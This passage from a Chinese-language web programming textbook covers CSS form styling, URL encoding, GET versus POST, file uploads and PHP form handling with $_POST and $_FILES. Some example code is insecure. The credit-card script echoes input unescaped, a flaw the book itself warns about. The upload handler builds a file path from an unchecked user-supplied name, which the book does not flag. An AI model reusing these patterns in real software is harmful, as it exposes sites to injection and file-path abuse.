    <label for="dreamjobtext">Dream Job:</label>
    <input type="text" name="dreamjob" id="dreamjobtext"
    value="Enter your dream job" />
    <input type="submit" value="Submit!" />
</div>
</form>
```

```css
input[type="text"] {
    background-color: #663AAB;
    border: 2px dashed red;
    color: white;
}
input[type="submit"] {
    background-color: white;
    border: 1px solid black;
    font-family: monospace;
    font-size: 1.5em;
    font-weight: bold;
}
```

![](img/b9238616310716971170a44e5b96fc70_241_0.png)

### 示例 6.20 样式化表单控件

CSS3 为属性选择器引入了更强大的语法。你的选择器可以匹配精确的属性值，或者以特定子字符串开头、结尾或包含该子字符串的属性。表 6.8 列出了可使用的各种模式。

| 语法 | 含义 |
| :--- | :--- |
| `[attr = "value"]` | 属性完全等于给定值 |
| `[attr ^= "value"]` | 属性以给定文本开头 |
| `[attr $= "value"]` | 属性以给定文本结尾 |
| `[attr *= "value"]` | 属性包含给定文本 |

### 表 6.8 CSS3 属性选择器

例如，要使页面上所有指向 cnn.com 故事的链接显示为红色，你可以这样写：

```css
a[href*="cnn.com"] {
 color: red;
}
```

不幸的是，样式化表单控件的支持在不同浏览器中不一致。例如，Apple 的 Safari 和 Microsoft 的 Internet Explorer 不总是允许更改输入文本框、按钮和其他控件的边框或字体。我们不会在此详细介绍样式化控件，但本章的参考部分链接到一个很棒的博客，详细介绍了许多优缺点以及浏览器一致性问题。尽管如此，由于许多页面都有表单，为表单控件选择一套好的样式可以使其与众不同，并为你的网页增添很多特色。请务必在多种浏览器中测试你的样式化表单，以确保它看起来符合你的要求。

表单的常见布局是：在左侧一列放置每个控件的标签，右对齐，表单控件本身在右侧一列，左对齐。许多 Web 开发者使用名为 table 的 HTML 元素来实现此目的。但这是不良做法；table 的用途是存储实际的数据表，而不是作为获取行和列布局的 hack。我们可以通过将标签向左浮动并设置特定宽度和右侧文本对齐来实现这样的布局。

假设我们有一个用于向论坛注册用户的表单，并且我们希望将其排列成刚才描述的两列布局。我们将通过给标签添加 heading 类来针对标签进行样式化。示例 6.21 显示了要样式化的表单代码，图 6.2 显示了其不悦目的外观。

```html
<form action="http://www.webstepbook.com/params.php">
<fieldset>
<legend>New User Signup</legend>
<label class="heading" for="name">Name:</label>
<input type="text" name="name" id="name" /> <br />
<label class="heading" for="address">Address:</label>
<input type="text" name="address" id="address" /> <br />
<label class="heading">Credit Card:</label>
<label><input type="radio" name="cc" value="visa" /> Visa</label>
<label><input type="radio" name="cc" value="mc" /> MasterCard</label>
<br />
<input type="submit" value="Sign Up" />
</fieldset>
</form>
```

### 示例 6.21 待样式化的表单

![](img/b9238616310716971170a44e5b96fc70_242_0.png)

### 图 6.2 初始表单的丑陋外观

示例 6.22 显示了创建两列布局所需的 CSS 代码。关键点是将所有带有 heading 类的 label 元素设置为向左浮动，宽度为 7em，文本右对齐。我们还通过在其元素上添加一些边框、边距和背景颜色，以及在整个 fieldset 上设置宽度和居中边距，清理了整体表单。图 6.3 显示了表单外观的大幅改进。





## 示例 6.22 表单布局的 CSS 代码

```css
fieldset {
  background-color: #ffffcc;
  margin-left: auto; margin-right: auto;
  width: 21em;
}
form {
  font-family: "Helvetica", sans-serif;
}
input {
  margin-bottom: 0.5em;
}
input[type="submit"] {
  font-weight: bold;
  margin-left: 10em;
}
label.heading {
  float: left;
  margin-right: 1em;
  text-align: right;
  width: 7em;
}
legend {
  background-color: white;
  border: 1px solid black;
  padding: 0.25em;
}
```

![](img/b9238616310716971170a44e5b96fc70_243_0.png)

## 图 6.3 改进后的表单外观

## 自检

- 4. 文本框上的 size 和 maxlength 属性有什么区别？这些属性对 textarea 无效；我们使用哪些属性来代替设置其大小？

- 5. 如果用户在下面的表单中输入姓名 "Jessica Miller" 并勾选两个框，表单将获取什么 URL（包括其完整的查询字符串）？表单代码有什么问题？

```html
<form action="http://www.webstepbook.com/params.php">
<div>
Name: <input type="text" name="name" />
Gender:
<input type="checkbox" name="male" /> Male
<input type="checkbox" name="female" /> Female
<input type="submit" />
</div>
</form>
```

- 6. 如何将单选按钮排列成一组，以便一次只能选中一个？

- 7. 下面的表单代码有什么问题？

```html
<form action="http://www.webstepbook.com/params.php">
<div>
Your favorite stooge
<input type="radio" name="stooge" /> Larry
<input type="radio" name="stooge" /> Moe
<input type="radio" name="stooge" /> Curly
<input type="submit" />
</div>
</form>
```

- 8. 使用哪两个标签来创建下拉列表框？如何将列表框中的项目分组？下拉列表框与多行列表框有什么区别？

- 9. 下面的表单代码有什么问题？

```html
<form action="http://www.webstepbook.com/params.php">
<div>
<select>
<option name="stooge">Larry</option>
<option name="stooge">Moe</option>
<option name="stooge">Curly</option>
</select>
<input type="submit" />
</div>
</form>
```

## 6.3 提交数据

在本节中，我们将探讨表单和查询参数如何提交到 Web 服务器的一些高级问题。这在以后我们使用服务器端编程语言编写的代码中处理该数据时非常重要。

### 6.3.1 URL 编码

表单提交时发送的参数成为 HTTP 请求的 URL 或请求数据包的一部分，这限制了参数值中可以出现的字符。例如，如果你想发送一个名为 icecream、值为 Ben&Jerrys 的参数，你可能会尝试以下 URL：

```
http://www.webstepbook.com/params.php?icecream=Ben&Jerrys
```

但这个 URL 会让 Web 服务器困惑，因为 & 也是用于分隔多个查询参数的字符。服务器实际上会认为你正在发送两个参数：一个名为 icecream，值为 Ben，另一个名为 Jerrys，值为空。这不是我们想要的。

**URL 编码** 替换查询参数中的字符，以便它们可以安全地传递到 Web 服务器。

我们已经讨论过 HTML 编码的概念，例如在编写网页时将 < 替换为 &lt; 实体。浏览器在将查询参数发送到 Web 服务器之前，会对其进行另一种编码。URL 编码不使用以 & 开头的实体，而是使用由 % 字符后跟字符代码数字组成的实体。例如，& 符号的编码是 %26，因此传递前面所示的 Ben&Jerrys 参数的正确方式如下：

```
http://www.webstepbook.com/params.php?icecream=Ben%26Jerrys
```

网上有所有字符及其 URL 编码等效项的表；本章的参考部分指向 w3schools.com 上的一个好表。但幸运的是，你通常不需要知道太多关于 URL 编码的内容就能应付。浏览器会在表单即将发送到服务器时自动对查询参数进行编码，因此你不需要手动编码它们。此外，Web 服务器通常也会为你手动解码参数。我们在这里主要介绍 URL 编码，以便你在提交的 URL 中的查询参数发现奇怪字符时了解它。

### 6.3.2 隐藏输入参数

有时你希望向服务器提交一个额外的查询参数，但又不希望它在表单的 UI 上可见。例如，也许你正在为在线商店创建网站，有几种产品的订单表单，但所有表单都提交到服务器上的同一个 URL。你需要在每个订单表单页面上有一个查询参数来指定正在订购哪种产品，但你不希望用户在页面上看到它。

可以使用隐藏输入参数来实现此效果。隐藏参数由 type 为 "hidden" 的 input 元素表示。隐藏参数还必须具有 name 和 value 属性，指定应传递到服务器的名称/值对。

```html
<form action="http://www.webstepbook.com/params.php">
<fieldset>
<label>Name: <input type="text" name="name" /></label> <br />
<label>Meal: <input type="text" name="meal" /></label> <br />
<label>Meat?
<input type="checkbox" name="meat" checked="checked" />
</label> <br />
</fieldset>

<!-- two hidden input parameters -->
<input type="hidden" name="organization" value="ScumCo" />
<input type="hidden" name="year" value="2008" />
<input type="submit" value="Submit Meal Preferences" />
</form>
```

![](img/b9238616310716971170a44e5b96fc70_246_0.png)

### 示例 6.23 隐藏输入参数

隐藏参数在屏幕上没有外观，但它会与页面上的所有其他参数一起发送到服务器。例如，如果你输入姓名 Jane、餐食 pizza，勾选 Meat 框，然后单击 Submit，浏览器将使用以下查询字符串向 http://www.webstepbook.com/params.php 的 Web 服务器页面发出请求：name=Jane&meal=pizza&meat=on&organization=ScumCo&year=2008

隐藏输入参数的提交值不能由用户直接更改，但如果有必要，我们稍后将学习如何使用 JavaScript 代码更改它。

### 6.3.3 HTTP 请求：GET 与 POST

在本教程的第一章中，在讨论 HTTP 协议基础知识之前，我们简要提到过，可以使用两种不同的 HTTP 请求方法从浏览器提交信息：GET 和 POST。当浏览器从 Web 服务器请求信息时，应使用 GET 请求；当浏览器向服务器提交新信息时，应使用 POST 请求。GET 请求将其信息作为查询参数在 URL 中传输，它从服务器请求。POST 请求将其查询参数嵌入到 HTTP 请求数据包的标题中，它们在 URL 中不可见。

> GET 请求
> 从 Web 服务器请求信息，在 URL 中传递查询参数。

GET 请求相对于 POST 请求有一些相对优势。许多开发人员和用户认为 GET 请求更容易理解，因为参数在 URL 中可见。此外，GET 请求的结果可以加书签或作为链接发送给朋友，因为有关请求的所有信息都在 URL 本身中。

> POST 请求
> 向服务器提交信息，在 HTTP 数据包内传递查询参数。

POST 请求相对于 GET 请求也有一些优势。GET 请求中可以放入的信息量非常有限，因为它必须放在 URL 中。查询参数的最大长度约为 100-200 个字符，不足以提交大量数据。此外，POST 请求不在 URL 和浏览器地址栏中显示查询参数这一事实可能是可取的，例如如果信息是私密或敏感的。





大多数浏览器对 GET 和 POST 请求的处理方式略有不同。浏览器假设 GET 请求只是向服务器请求一些信息，并且在必要时可以重复该请求而不会产生任何负面副作用。然而，POST 请求可能是更敏感的操作，例如向在线商店提交要购买的订单。如果用户意外发送了两次 POST 请求（例如，按两次提交按钮，或在提交后刷新浏览器页面），订单可能会被提交两次。为避免此类情况，大多数浏览器在重新发送 POST 请求前会提示用户。例如，图 6.4 显示了在 Firefox 3 中尝试重复 POST 请求时弹出的对话框。

![](img/b9238616310716971170a44e5b96fc70_247_0.png)

### 图 6.4 在 Firefox 3 中重新提交 POST 请求

由于 GET 请求稍微简单一些，因此我们迄今在本章的表单中一直使用它们。但实际上，本章前面显示的许多表单实际上应该使用 POST 请求，因为它们涉及提交诸如餐饮偏好之类的数据到服务器，服务器大概会将数据保存到主列表中。我们选择使用 GET 请求，是为了让你更容易看到正在传递的参数，但如果这是用于真实网站，使用 POST 会更好。

修改表单以使用 POST 请求很简单。为此，向 form 标签添加一个值为 "post" 的 method 属性。（属性值必须为小写才被视为有效 HTML。）你也可以对 GET 请求使用值为 "get" 的 method，但没有必要这样做，因为 GET 是默认值。

```
<form action="http://www.webstepbook.com/params.php" method="post">
<fieldset>
<label>Name: <input type="text" name="name" /></label> <br />
<label>Meal: <input type="text" name="meal" /></label> <br />
<label>Meat:
<input type="checkbox" name="meat" checked="checked" />
</label> <br />
<input type="hidden" name="organization" value="ScumCo" />
<input type="submit" value="Submit Meal Preferences" />
</fieldset>
</form>
```

### 示例 6.24 使用 POST 请求的表单

示例 6.24 显示了一个使用 POST 请求的表单。（未显示其输出，因为在页面上使用 POST 请求与使用 GET 请求没有区别。）如果你提交其表单，浏览器地址栏中看到的 URL 不会包含任何查询参数信息，但参数仍然会被传输到服务器。例如，如果你输入姓名 Jane、餐食 pizza，勾选 Meat 复选框，然后单击 Submit 按钮，浏览器将向以下 URL 发出请求：但是，如果你阅读结果页面上的输出，你会发现页面确实接收了所有输入的参数名称/值。本章后面我们将学习服务器端程序如何与发送给它们的查询参数进行交互。

在创建自己的表单时，你通常应根据这些请求类型的原始含义在 GET 和 POST 之间进行选择。也就是说，如果你只是向服务器请求需要参数的某些信息（例如请求文章或查看画廊中特定页面的照片），使用 GET 请求更好。但如果你要提交新数据供服务器保存，POST 是合适的选择。例如，在本章中我们的第一个搜索 Google 的表单中，GET 是正确的选择，因为我们正在从 Google 检索信息（搜索结果）。但在提交餐饮偏好或信用卡信息的表单中，大概这些信息旨在由服务器保存，因此应将其作为 POST 发送。

## 6.3.4 上传文件

| 元素 | input |
| :--- | :--- |
| 描述 | 文件上传（内联） |
| 语法 | `<input type="file" name="parameter" attributes />` |

表单还可以包含一个控件，允许用户选择要上传到 Web 服务器的文件。为此，请使用 type 为 "file" 的 input 元素。该元素应像其他查询参数一样具有 name 属性。单个 input 标签会导致页面上同时出现文本字段和 Browse 按钮。你还可以提供 size 属性来控制文本字段的字符宽度。

要正确上传文件，还必须在 form 标签本身上设置两个属性值。第一是表单的 method 必须为 "post"；GET 请求说不通，因为无法将文件压缩到请求 URL 中。必须在 form 标签上设置的第二个属性是一个名为 enctype 的新属性。其值应设置为 "multipart/form-data"。此参数告诉浏览器以何种方式对表单的数据片段进行编码；我们指定表单包含多种类型的数据（普通查询参数和要上传的文件）。示例 6.25 演示了带有文件上传控件的表单。

```
<form action="http://www.webstepbook.com/params.php"
enctype="multipart/form-data" method="post">
<fieldset>
<label>Name: <input type="text" name="name" /></label> <br />
<label>Meal: <input type="text" name="meal" /></label> <br />
Your picture:
<input type="file" name="pic" size="60" /> <br />
<input type="submit" value="Submit Preferences" />
</fieldset>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_248_0.png)

### 示例 6.25 文件上传

如果你浏览到某个文件并提交表单，你会注意到目标 Web 应用程序 params.php 已接收该文件并将其内容作为输出显示。本章后面我们将学习如何编写与上传的文件交互的服务器端代码。

关于文件上传的一个与安全相关的特性是，与 input 标签的大多数用法不同，你不允许在 type 为 file 的 input 上指定 value 属性。这是出于安全考虑；如果允许文件名的初始值，恶意网页可以使用它来指定你磁盘上敏感个人文件的名称，然后自动提交表单。攻击者将在未经你许可的情况下获得你的敏感数据！

在 HTML5 中，有一个专门用于文件输入字段的新属性，称为 accept，它允许你限制表单应允许用户提交的数据类型。accept 属性的值应为一个字符串，表示一个或多个 MIME 类型（参见第 1 章），用于你想要允许的数据类型。例如，如果你希望用户仅上传 JPG/G 图像文件，而不上传文本文件、音乐文件或其他图像格式等其他类型的数据，你可以在 input 标签上指定以下属性：

```
<input type="file" name="pic" size="60" accept="image/jpeg" />
```

你可以允许由管道字符 | 分隔的多种格式，例如 "image/jpeg|image/gif"。你可以指定通配符，例如 "image/*"，以允许任何图像 MIME 类型。

截至撰写本文时，当前 Web 浏览器对 accept 属性的支持相当薄弱。大多数浏览器会忽略它或执行得不够好。一些浏览器使用它来限制在选择要上传的文件时弹出的 Browse 对话框中出现的文件类型。它是一个有用的属性，但可能不应依赖它来严格限制上传的数据。

## 自我检查

- 10. 获取页面 params.php 的正确编码 URL 是什么，其中查询参数 title 的值为 Math & Science Basics，参数 equation 的值为 1 + 1 = 2？（你可能需要查阅本章末尾的 URL 编码参考来找出答案。）
- 11. 隐藏输入参数与普通文本框有何不同？为什么不直接使用文本框而不是隐藏输入参数，以便用户可以在需要时查看和更改参数的值？
- 12. GET 和 POST 请求之间的主要区别是什么？你如何知道何时使用每个？
- 13. 对于以下每个表单请求，GET 或 POST 哪个更合适？
  - 向 Google 发送搜索查询
  - 从 Amazon.com 购买产品
  - 向航空公司提交你的素食餐偏好
  - 在 Zillow.com 上询问你房子的最新价值
  - 在 YouTube 视频上写评论





## 6.4 在 PHP 中处理表单数据

目前为止的所有表单要么将数据提交给预先存在的源（例如 Google），要么提交给我们自己的 params.php（该文件仅回显查询参数值）。当你编写服务器端代码来处理表单数据时，表单会变得有趣得多。在接下来的章节中，我们将指导表单提交到我们自己的服务器端程序，并学习如何让该程序处理数据。

### 6.4.1 超全局关联数组

处理表单数据的 PHP 程序与其他 PHP 程序大体相同。PHP 有几个特殊的全局变量，称为超全局变量，在所有代码中都可见。这些变量的名称全为大写，并且始终以下划线开头。例如，$_SERVER 包含有关当前 Web 服务器的信息，$_POST 包含提交的任何表单 POST 参数。表 6.9 列出了最常用的超全局数组。

这些超全局变量中的每一个都是一种特殊的数组，称为关联数组（有时也称为字典或哈希）。关联数组是索引不是整数的数组。PHP 中的数组索引可以是任何类型，例如字符串或实数。例如，示例 6.26 中的代码也许出人意料地是合法的。它创建一个包含两个元素的关联数组。值 23 存储在索引 "hi" 处，值 42 存储在索引 3.14 处。

> 关联数组
> 其索引不一定是整数的数组，例如 PHP 的超全局数组：

```
$a = array();
$a["hi"] = 23;
$a[3.14] = 42;
```

示例 6.26 创建关联数组

如果你以前没有见过关联数组，前面的代码可能看起来非常奇怪。"hi" 或 3.14 作为索引的想法，与你可能已经习惯的以 0 为基础的整数作为索引的概念相矛盾。常规数组是将数字（索引）与值（元素）关联起来的一种方式；关联数组只是这一相同概念的更通用版本。它将索引与某个元素值关联起来，而不考虑该索引的类型或其值。关联数组的索引更常被称为键。

> 键
> 关联数组中存储关联元素值的索引。

| 超全局数组 | 描述 |
|---|---|
| $_GET, $_POST | 请求查询参数，分别仅用于 GET 或 POST 请求 |
| $_SERVER | 关于 Web 服务器的信息 |
| $_FILES | 用户在此请求中上传的任何文件 |
| $_SESSION, $_COOKIE | 与有状态 Web 会话和用户 Cookie 相关的信息 |
| $_REQUEST | 所有请求参数（GET、POST、Cookie、会话等的并集） |
| $_ENV | Web 服务器上设置的环境变量 |

表 6.9 PHP 超全局关联数组

PHP 将提交到你程序的任何查询参数存储在名为 $_GET 和 $_POST 的全局关联数组中。要检索查询参数的值，访问数组时将该参数的名称用引号括起来作为键。通用语法如示例 6.27 所示。

```
$_GET["parameter name"]    # for a GET request
$_POST["parameter name"]   # for a POST request
```

示例 6.27 访问查询参数的语法模板

本章前面我们编写了一个用于提交信用卡号码的表单。现在让我们编写该表单的一个修改版本，该表单将提交到我们将编写的名为 process.php 的程序。表单代码如示例 6.28 所示。

```
<form action="process.php" method="post">
<div>
<input type="radio" name="ccard" value="visa" /> Visa
<input type="radio" name="ccard" value="mastercard" /> MasterCard
<input type="radio" name="ccard" value="discover" /> Discover <br />
Credit card number:
<input type="text" name="ccnumber" size="20" /> <br />
<input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_251_0.png)

示例 6.28 提交到自定义 PHP 脚本的表单

假设我们想显示一条消息，告知用户卡片已被扣款。当我们将表单提交到 process.php 时，由于表单使用 method "post"，所使用的卡片类型将位于 $_POST 数组的索引 "ccard" 处，信用卡号码位于索引 "ccnumber" 处。我们的 PHP 代码可以从数组中提取参数值，并在其输出的页面中使用它们。

示例 6.29 演示了处理表单参数。代码将放置在与 HTML 文件同一文件夹中名为 process.php 的文件中，以匹配表单的 action 属性。与 $_POST 一起使用的索引必须与相应 HTML 表单参数的 name 属性完全匹配。该示例还显示了如果用户选择了卡片类型 MasterCard、号码 4000100020003000 并提交表单，浏览器中将出现的 HTML 输出。

```
<?php
$creditcard = $_POST["ccard"];
$ccnum = $_POST["ccnumber"];
?>
<!DOCTYPE html>
<html>
<head>
<title>Credit Card Billing</title>
</head>
<body>
<h1>Thank You</h1>
<p>
Your <?= $creditcard ?> card, number <?= $ccnum ?>, has
been successfully charged $1,000,000. Thank you!
</p>
</body>
</html>
```

```
Thank You

Your mastercard credit card, number 4000100020003000, has been successfully charged $1,000,000 Thank you!
```

示例 6.29 PHP 表单处理代码

### 6.4.2 使用 $_GET 和 $_POST

$_GET、$_POST 和其他关联数组可以以与常规数组相同的许多方式进行检查和操作。count 函数报告关联数组中的元素数量。print_r 函数打印关联数组内容的显示。（这就是我们的 params.php 服务所做的。）将全局数组的内容打印出来以查看传递到你 PHP 程序的查询参数，是一个有用的调试工具。如示例 6.30 所示。

```
<pre>
<?php
print_r($_POST);
?>
</pre>
```

示例 6.30 打印查询参数以进行调试

请注意，print_r 调用被包装在 pre 块中，因此你将看到等宽字体并保留空白。如果将上述代码放入 process.php 的主体中，并且之前的表单使用相同的示例输入提交，将产生以下输出：

```
Array
(
    [cccard] => mastercard
    [ccnumber] => 4000100020003000
)
```

foreach 循环仍然适用于关联数组，但它只生成元素的值，而不生成它们关联的索引。如果你想同时获取两者，则必须使用修改后的 foreach 语法，遵循示例 6.31 所示的模板。

```
foreach ($array as $index => $element) {
    statements;
}
```

示例 6.31 遍历关联数组的 foreach 循环语法模板

示例 6.32 中的代码演示了此语法。显示的输出是如果用户选择了 MasterCard 和信用卡号码 4000100020003000 并提交表单时将出现的内容。

```
<ul>
<?php
foreach ($_POST as $param => $value) {
?>
<li>The parameter named <?= $param ?> has value <?= $value ?></li>
<?php
}
?>
</ul>
```

- 参数名为 ccard 的参数值为 mastercard
- 参数名为 ccnumber 的参数值为 4000100020003000

示例 6.32 使用 foreach 循环遍历关联数组

PHP 有几个可用于关联数组的函数。例如，你不希望在关联数组上使用 sort 函数，因为它会破坏其键并用连续整数索引替换它们。但是 ksort 和 asort 将分别按键的顺序或元素值的顺序正确排序关联数组。表 6.10 列出了其他几个有用的关联数组函数。

| 函数 | 描述 |
| :--- | :--- |
| ksort(a), krsort(a) | 按键（索引）排序，正序或逆序，原地排序 |
| asort(a), arsort(a) | 按元素值排序，正序或逆序，原地排序 |
| array_keys(a), array_values(a) | 返回一个包含给定关联数组中所有键或值的数组 |

表 6.10 关联数组函数

我们之前看到，当表单有一个复选框时，如果复选框被选中，它将以值 on 提交为查询参数，如果未选中，则不会提交。假设我们在信用卡表单中添加一个复选框，用于选择事务的快递配送。示例 6.33 显示了表单，以及如果用户再次选择卡片类型 MasterCard、号码 4000100020003000、选中快递配送复选框并提交表单，process.php 将产生的输出。





```html
<form action="process.php" method="post">
<div>
<input type="radio" name="ccard" value="visa" checked="checked" />
Visa
<input type="radio" name="ccard" value="mastercard" /> MasterCard
<input type="radio" name="ccard" value="discover" /> Discover <br />
Credit card number:
<input type="text" name="ccnumber" size="20" /> <br />
<label>
<input type="checkbox" name="express" />
Express shipping? ($10 extra)
</label> <br />
<input type="submit" />
</div>
</form>
```

- 参数名为 ccard 的值为 mastercard
- 参数名为 ccnumber 的值为 4000100020003000
- 参数名为 express 的值为 on

## 示例 6.33 处理带复选框的表单

如果提交表单时复选框未被选中，参数 express 不会被提交，因此 $_POST 数组中索引 "express" 处没有值。在这种情况下，我们将看到示例 6.34 所示的输出。

- 参数名为 ccard 的值为 mastercard
- 参数名为 ccnumber 的值为 4000100020003000

## 示例 6.34 复选框未选中时的表单输出

您的表单处理代码可能应该为 express 客户和非常规客户生成不同的输出。您可能会想写这样的语句：

```php
if ( $_POST["express"] == "on") { # this does not work
}
```

![](img/b9238616310716971170a44e5b96fc70_254_0.png)

但是，如果用户没有勾选复选框，这段代码会导致出现警告消息。因为 express 可能不会被提交，所以 $_POST 中索引 ["express"] 处可能没有存储值。如果变量未设置，你就无法检查它是否等于像 "on" 这样的值。PHP 有一个名为 isset 的函数，你可以用它来测试给定变量是否已设置并具有任何值。正确的测试如下：

```php
if ( isset($_POST["express"]) ) {
... 
}
```

示例 6.35 显示了 process.php 的新版本，演示了使用 isset 向 express 客户显示不同消息的测试。所示输出是用户选择 MasterCard 卡类型、输入号码 4000100020003000、勾选 express 送货复选框并提交表单时会出现的内容。

```php
<?php
$creditcard = $_POST["ccard"];
$ccnum = $_POST["ccnumber"];
?>
<!DOCTYPE html>
<html>
<head>
<title>Credit Card Billings</title>
</head>
<body>
<h1>Thank You</h1>
<p>
Your <?=$creditcard ?> card, number <?=$ccnum ?>, has
been successfully charged $1,000,000. Thank you!
</p>
<?php
if (isset($_POST["express"])) {
?>
<p>Thanks for using express shipping.
Your card was charged an additional $10.
</p>
<?php
}
?>
</body>
</html>
```

感谢您的惠顾

您的万事达卡，号码 4000100020003000，已成功扣款 $1,000,000。谢谢！

感谢使用快递送货。您的卡额外扣款了 $10

## 示例 6.35 处理复选框的表单

## 安全提示

- 对查询参数进行 HTML 编码

![](img/b9238616310716971170a44e5b96fc70_255_0.png)

信不信由你，我们展示的简单表单处理示例包含一个严重的安全问题！我们的 process.php 代码读取查询参数并立即将其回显到结果页面。但如果用户将 HTML 标签作为信用卡号码输入，这些标签将被注入到 process.php 结果页面。这可能很危险，因为它允许表单提交者向您的页面注入文本、HTML 标签和/或图像。在将任何处理表单的 PHP 程序放到公共网页之前，您可能希望查找有关 htmlspecialchars 函数的更多信息，该函数将这些值编码为 HTML 安全的等效值。

```php
$name = htmlspecialchars($_POST["name"]); # prevent HTML injection
?>
<h1>Welcome, <?=$name ?></h1>
```

有关安全性和 HTML 表单的更详细讨论，请参见安全章节。

查询参数的一个特殊情况是，当表单有一个启用了 multiple 属性的选择框时，如示例 6.36 的代码所示。在这种情况下，用户可能从列表中选择了不止一个值。

```html
<select name="vehicletype[]" size="4" multiple="multiple">
<option>Truck</option>
<option>SUV</option>
<option>Car</option>
<option>Hybrid</option>
<option>Motorcycle</option>
</select>
```

## 示例 6.36 带有 multiple 属性的选择框表单

PHP 通过让 $_GET 或 $_POST 中的索引存储数组而不是单个值来表示这一点。您的 PHP 代码可以先从请求关联数组中提取该数组，然后遍历其元素来按需处理，如示例 6.37 所示。

```php
$vehicles = $_POST["vehicletype"];
for ($i = 0; $i < count($vehicles); $i++) {
print "You selected the following vehicle: {$vehicles[$i]}\n";
}
```

## 示例 6.37 访问多个选定的元素

## 6.4.3 处理上传的文件

虽然几乎所有查询参数都存储在 PHP 的 $_GET 和 $_POST 数组中，但上传的文件处理方式不同。一个名为 $_FILES 的二维超全局关联数组存储有关任何上传文件的信息。$_FILES 数组的键是任何文件输入参数的名称。例如，如果您的表单有一个类型为 "file" 且名称为 "bizreport" 的 input 标签，则 $_FILES["bizreport"] 中会存储一个值。

事情变得令人困惑的地方在于：$_FILES 中每个键关联的值本身也是关联数组，其键是关于文件的各种属性，例如 "name" 和 "size"。因此，如果您为 bizreport 文件参数上传了一个名为 "sales.txt"、大小为 1066 字节的文件，则以下语句为真：

- $_FILES["bizreport"]["name"] == "sales.txt"
- $_FILES["bizreport"]["type"] == "text/plain"
- $_FILES["bizreport"]["size"] == 1066

用一个完整的例子更容易理解。回忆本章前面“上传文件”部分中示例 6.25 的表单，此处再次显示为示例 6.38。我们已将表单的 action 设置为我们将创建的一个名为 upload.php 的新页面。

```html
<form action="upload.php" enctype="multipart/form-data" method="post">
<fieldset>
<label>Name: <input type="text" name="name" /></label> <br />
<label>Meal: <input type="text" name="meal" /></label> <br />
Your picture:
<input type="file" name="pic" size="60" /> <br />
<input type="submit" value="Submit Preferences" />
</fieldset>
</form>
```

## 示例 6.38 文件上传表单

upload.php 的初始内容如示例 6.39 所示，这也显示了如果用户输入名为 Suzi、餐点为 pizza，并为她的图像上传一个名为 smiley.jpg、大小为 3023 字节的文件时会产生的输出。

```php
<pre>
<?php
print_r($_POST);
print "\ncontents of FILES array:\n";
print_r($_FILES);
?>
</pre>
Array
(
    [name] => Suzi
    [meal] => pizza
)
contents of FILES array:
Array
(
    [pic] => Array
        (
        [name] => smiley.jpg
        [type] => image/jpeg
        [tmp_name] => /private/var/tmp/php398.tmp
        [error] => 0
        [size] => 3023
        )
)
```

## 示例 6.39 upload.php 的内容

打印有关上传文件的信息是一回事，但如何在服务器上实际访问和处理该文件呢？这就有点棘手了。当用户上传文件时，PHP 不会将其保存到程序当前目录下的上传文件名中；这会带来安全风险，因为用户可以上传 PHP 脚本和其他文件，然后导致服务器执行它们。相反，PHP 将上传的文件存储在临时目录中，文件名毫无意义，例如 php398.tmp。您可以通过访问 $_FILES 中该查询参数关联数组内的 "tmp_name" 来找出任何上传文件的临时文件名。换句话说：

`$_FILES["parameter"]["tmp_name"]`

如果您的程序想将文件存储在更永久的位置，则需要使用 move_uploaded_file 函数，该函数接受两个参数：源文件名和目标文件名。

您还应使用 is_uploaded_file 函数，以确保在尝试移动文件之前文件已成功上传到服务器。表 6.11 总结了这些函数。

| 函数 | 描述 |
| :--- | :--- |
| is_uploaded_file(f) | 如果给定文件名存在且表示上传的临时文件，则返回 TRUE |
| move_uploaded_file(f, dst) | 将上传的文件从其临时位置移动到您指定的位置 |

表 6.11 PHP 上传文件函数

我们总体建议的获取和保存上传文件的模板如下：

```php
if (is_uploaded_file($_FILES["parameter"]["tmp_name"])) {
    move_uploaded_file($_FILES["parameter"]["tmp_name"],
        "destination filename");
}
```

例如，假设我们想将用户上传的每个图像保存到服务器上的 images/ 子目录中。我们将给图像一个与上传它的用户相关的文件名。保存图像后，我们将在页面上显示所有用户上传的图像，每个图像在其自己的 img 标签中。

```php
<?php
$name = $_POST["name"];
if (is_uploaded_file($_FILES["pic"]["tmp_name"])) {
    move_uploaded_file($_FILES["pic"]["tmp_name"], "images/$name.jpg");
}
foreach (glob("images/*.jpg") as $image) {
    ?>
    <img src="<?=$image ?>" alt="user image" /> <?=$image ?> <br />
    <?php
}
?>
```

## 示例 6.40 文件上传处理代码

## 自我检查

- 14. 什么是超全局？关联数组和普通数组有什么区别？
- 15. 哪个 PHP 表达式会检索名为 address 的 GET 查询参数的值？如何检查用户是否勾选了名为 vegetarian 的参数的复选框？
- 16. 假设用户提交了一个名为 name 的查询参数中的姓名，以及一个名为 age 的参数中的年龄。编写 PHP 代码来处理此操作并显示诸如“你好 Jim，你 47 岁了。那很老！”或者“你好 Suzy，你 19 岁。多么年轻！”之类的消息！
- 17. 哪个超全局数组包含有关上传文件的信息？哪段代码会从名为 turnin 的查询参数中获取上传的文件并将其保存为文件名 hw/hw1.java？
- 18. 哪段代码可以确保前一个问题中的上传文件只有在文件名以 .java 结尾且文件大小至少为 256 字节时才会被接受？





## 6.5 案例研究：词汇测验

本节我们将构建一个更大的程序，用于测试用户对GRE词汇单词的掌握情况。该程序与上一章中的“每日一词”案例研究有些相似。我们将使用相同的words.txt单词和定义文件，但这次我们不会简单地向用户展示一个随机单词及其定义，而是选择一个随机单词，向用户展示5个随机定义，并让他们猜测哪个是正确的。一旦用户提交答案，我们会告诉他/她是否正确，并提出另一个问题。页面将记录用户回答了多少个问题以及有多少个正确。图6.5显示了页面的期望外观。

### 马蒂的GRE词汇测验

不正确；palate的正确定义是：
"口腔顶部，将口腔与鼻腔分开"

您的得分：4 / 7

### loquacious - 形容词

- a. 话多的；啰嗦的
- b. 倾向于或旨在引起延迟的
- c. 多毛的
- d. 缺乏敏锐或敏捷的感觉或智力；迟钝的，愚蠢的；难以理解的；思想或表达不清晰或不精确的
- e. 效果；不再肥沃的；磨损的

### 图6.5 词汇测验页面的期望外观

像这样的复杂页面最好分阶段完成。以下是我们逐步解决这个问题的建议顺序：

- 1. 编写PHP代码，随机选择一个词性（名词、动词或形容词），然后从文件中随机抓取5个使用该词性的单词。
- 2. 在HTML页面上显示这5个单词供用户选择。
- 3. 添加HTML代码，以便用户可以提交对正确定义的猜测。
- 4. 编写PHP代码来处理提交的猜测，以便服务器可以识别猜测是否正确。
